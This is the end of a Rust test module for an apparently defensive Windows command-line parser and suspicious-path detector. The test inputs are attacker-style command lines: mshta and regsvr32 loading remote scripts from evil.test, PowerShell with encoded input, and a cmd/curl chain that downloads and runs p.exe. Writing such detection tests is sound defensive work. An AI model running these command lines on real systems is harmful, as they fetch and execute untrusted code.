        assert!(suspicious_path_reason(r"\\10.0.0.5\share\agent.exe").is_some());
        assert!(suspicious_path_reason(r"C:\Users\Alice\doc.txt:evil.exe").is_some());
        assert!(suspicious_path_reason(r"C:\Windows\System32\svchost.exe").is_none());
        assert!(suspicious_path_reason(r"C:\Program Files\Vendor\app.exe").is_none());
    }

    #[test]
    fn leftmost_extension_and_bare_system_exe_and_host_payload_regressions() {
        let mut env = EnvMap::default();
        env.insert("SystemRoot", r"C:\Windows");
        env.insert("ProgramFiles", r"C:\Program Files");
        env.insert("TEMP", r"C:\Users\Alice\AppData\Local\Temp");

        // 1. Earliest extension boundary: `.bat` before `.exe`
        let bat = parse_command_line(
            r"C:\Users\Public\dropper.bat C:\Windows\System32\calc.exe",
            &env,
        );
        assert_eq!(bat.executable, r"C:\Users\Public\dropper.bat");
        assert_eq!(
            bat.arguments.as_deref(),
            Some(r"C:\Windows\System32\calc.exe")
        );

        // 2. Earliest extension boundary: `.vbs` before `.com` URL
        let vbs = parse_command_line(r"C:\Temp\stage.vbs https://evil.com", &env);
        assert_eq!(vbs.executable, r"C:\Temp\stage.vbs");
        assert_eq!(vbs.arguments.as_deref(), Some("https://evil.com"));

        let vbs_path = parse_command_line(r"C:\Temp\stage.vbs https://evil.com/p", &env);
        assert_eq!(vbs_path.executable, r"C:\Temp\stage.vbs");
        assert_eq!(vbs_path.arguments.as_deref(), Some("https://evil.com/p"));

        // 3. Bare system executable resolution
        assert_eq!(
            parse_command_line("powershell -e AAAA", &env).executable,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
        );
        assert_eq!(
            parse_command_line("pwsh -File C:\\Temp\\a.ps1", &env).executable,
            r"C:\Program Files\PowerShell\7\pwsh.exe"
        );
        for (bare, expected) in [
            ("cmd /c whoami", r"C:\Windows\System32\cmd.exe"),
            (
                "wscript C:\\Temp\\a.vbs",
                r"C:\Windows\System32\wscript.exe",
            ),
            (
                "cscript //nologo C:\\Temp\\a.vbs",
                r"C:\Windows\System32\cscript.exe",
            ),
            (
                "mshta https://evil.test/a.hta",
                r"C:\Windows\System32\mshta.exe",
            ),
            (
                "rundll32 C:\\Temp\\a.dll,Run",
                r"C:\Windows\System32\rundll32.exe",
            ),
            (
                "regsvr32 /s C:\\Temp\\a.dll",
                r"C:\Windows\System32\regsvr32.exe",
            ),
        ] {
            assert_eq!(
                parse_command_line(bare, &env).executable,
                expected,
                "cmd={bare}"
            );
        }

        // 4. rundll32 with unquoted spaces before comma
        let rundll = parse_command_line(r"rundll32.exe C:\Program Files\App\evil.dll,Entry", &env);
        assert_eq!(rundll.executable, r"C:\Windows\System32\rundll32.exe");
        assert_eq!(
            rundll.hosted_target.as_deref(),
            Some(r"C:\Program Files\App\evil.dll")
        );

        // 5. regsvr32 /i: URL must NOT resolve to Microsoft scrobj.dll; local /i: scriptlet MUST resolve
        let regsvr_url = parse_command_line(
            "regsvr32 /s /n /u /i:https://evil.test/a.sct scrobj.dll",
            &env,
        );
        assert_eq!(regsvr_url.executable, r"C:\Windows\System32\regsvr32.exe");
        assert_eq!(regsvr_url.hosted_target, None);

        let regsvr_local = parse_command_line(
            r#"regsvr32 /s /n /u /i:"C:\Users\Public\my payload.sct" scrobj.dll"#,
            &env,
        );
        assert_eq!(
            regsvr_local.hosted_target.as_deref(),
            Some(r"C:\Users\Public\my payload.sct")
        );

        // 6. cmd.exe /c and /k payload extraction
        let cmd_bat = parse_command_line(r"cmd.exe /c C:\Users\Public\backdoor.bat", &env);
        assert_eq!(cmd_bat.executable, r"C:\Windows\System32\cmd.exe");
        assert_eq!(
            cmd_bat.hosted_target.as_deref(),
            Some(r"C:\Users\Public\backdoor.bat")
        );

        let cmd_k = parse_command_line(r#"cmd /q /k "%TEMP%\stage script.cmd" --silent"#, &env);
        assert_eq!(
            cmd_k.hosted_target.as_deref(),
            Some(r"C:\Users\Alice\AppData\Local\Temp\stage script.cmd")
        );

        let cmd_chain = parse_command_line(
            r"cmd.exe /c curl https://evil.test/p.exe -o C:\Temp\p.exe && C:\Temp\p.exe",
            &env,
        );
        assert_eq!(cmd_chain.hosted_target.as_deref(), Some(r"C:\Temp\p.exe"));
    }
}
